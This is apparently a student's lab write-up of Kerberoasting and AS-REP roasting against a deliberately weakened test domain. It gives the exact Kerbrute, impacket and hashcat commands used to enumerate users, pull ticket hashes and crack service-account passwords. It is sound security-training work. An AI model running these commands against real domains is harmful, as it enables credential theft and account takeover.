# 03 – Attacks: Kerberoasting and AS-REP Roasting

All attacks were run from the Kali VM (10.10.10.30) against DC01 (10.10.10.10),
domain `lab.local`. Kali is not domain-joined – it plays an attacker on the
same network.

## Deliberate weaknesses added (Phase 3)
To make the domain attackable, I added on DC01:
- `svc-sql` – a service account with an SPN (`MSSQL/sql01.lab.local`) and a
  weak, crackable password → vulnerable to **Kerberoasting**
- `svc-backup` – an account with **"Do not require Kerberos preauthentication"**
  enabled → vulnerable to **AS-REP roasting**

Both passwords were chosen from rockyou.txt on purpose, verified with:
```
grep -x '<password>' /usr/share/wordlists/rockyou.txt
```

---

## 1. User enumeration with Kerbrute
Kerbrute abuses Kerberos pre-authentication to check which usernames are valid,
without logging in.

```
kerbrute userenum -d lab.local --dc 10.10.10.10 userlist.txt
```

Result: 4 of 8 names came back VALID (svc-sql, svc-backup, jwelles, ppalmer).

Note: the invalid ones (e.g. `panam.palmer`) exist but under a different logon
name – `ppalmer` is valid, so that is the real sAMAccountName. The name in the
list must match the account's logon name exactly.

![Kerbrute enumeration](images/kerbrute.png)

---

## 2. Kerberoasting (svc-sql)
Any domain user can request a service ticket for an account with an SPN. The
ticket is encrypted with the service account's password hash, so the hash can
be cracked offline.

Request the ticket (authenticated as any valid domain user):
```
impacket-GetUserSPNs -request -dc-ip 10.10.10.10 lab.local/svc-backup:'<password>'
```

This returned a `$krb5tgs$` hash for svc-sql. Saved to `kerb_hash.txt`.

Crack it (mode 13100 = Kerberoast TGS-REP):
```
hashcat -m 13100 kerb_hash.txt /usr/share/wordlists/rockyou.txt
```

Result: password cracked → `[the cracked password]`

![Kerberoast hash](images/kerberoast-hash.png)
![Kerberoast cracked](images/kerberoast-cracked.png)

Error I hit on the way: authenticating as `ppalmer` failed with LDAP
`data 52e`... actually `data 773`, which means the password was correct but the
account was flagged "must change password at next logon". Switched to svc-backup.

---

## 3. AS-REP Roasting (svc-backup)
If an account has preauthentication disabled, anyone can request its AS-REP
without knowing the password. Part of that response is encrypted with the
account's password hash → crackable offline.

```
impacket-GetNPUsers -dc-ip 10.10.10.10 lab.local/svc-backup -no-pass -request
```

This returned a `$krb5asrep$` hash (no credentials needed). Saved to
`asrep_hash.txt`.

Crack it (mode 18200 = AS-REP):
```
hashcat -m 18200 asrep_hash.txt /usr/share/wordlists/rockyou.txt
```

Result: password cracked → `[the cracked password]`

![AS-REP hash](images/asrep-hash.png)
![AS-REP cracked](images/asrep-cracked.png)

---

## Notes
- Hashcat ran on **CPU** inside the VM (VirtualBox doesn't pass the GPU through),
  so cracking was slower than on the host's RTX 3060. Fine for rockyou passwords.
- "Watchdog: Hardware monitoring interface not found" is a harmless VM warning –
  hashcat just can't read temperature sensors.

## What I learned
- [In your own words: how Kerberoasting works – why any domain user can pull the hash]
- [In your own words: how AS-REP roasting works – why it needs no password]
- [The difference between hashcat modes 13100 and 18200]
- [What LDAP error 773 vs 52e mean]
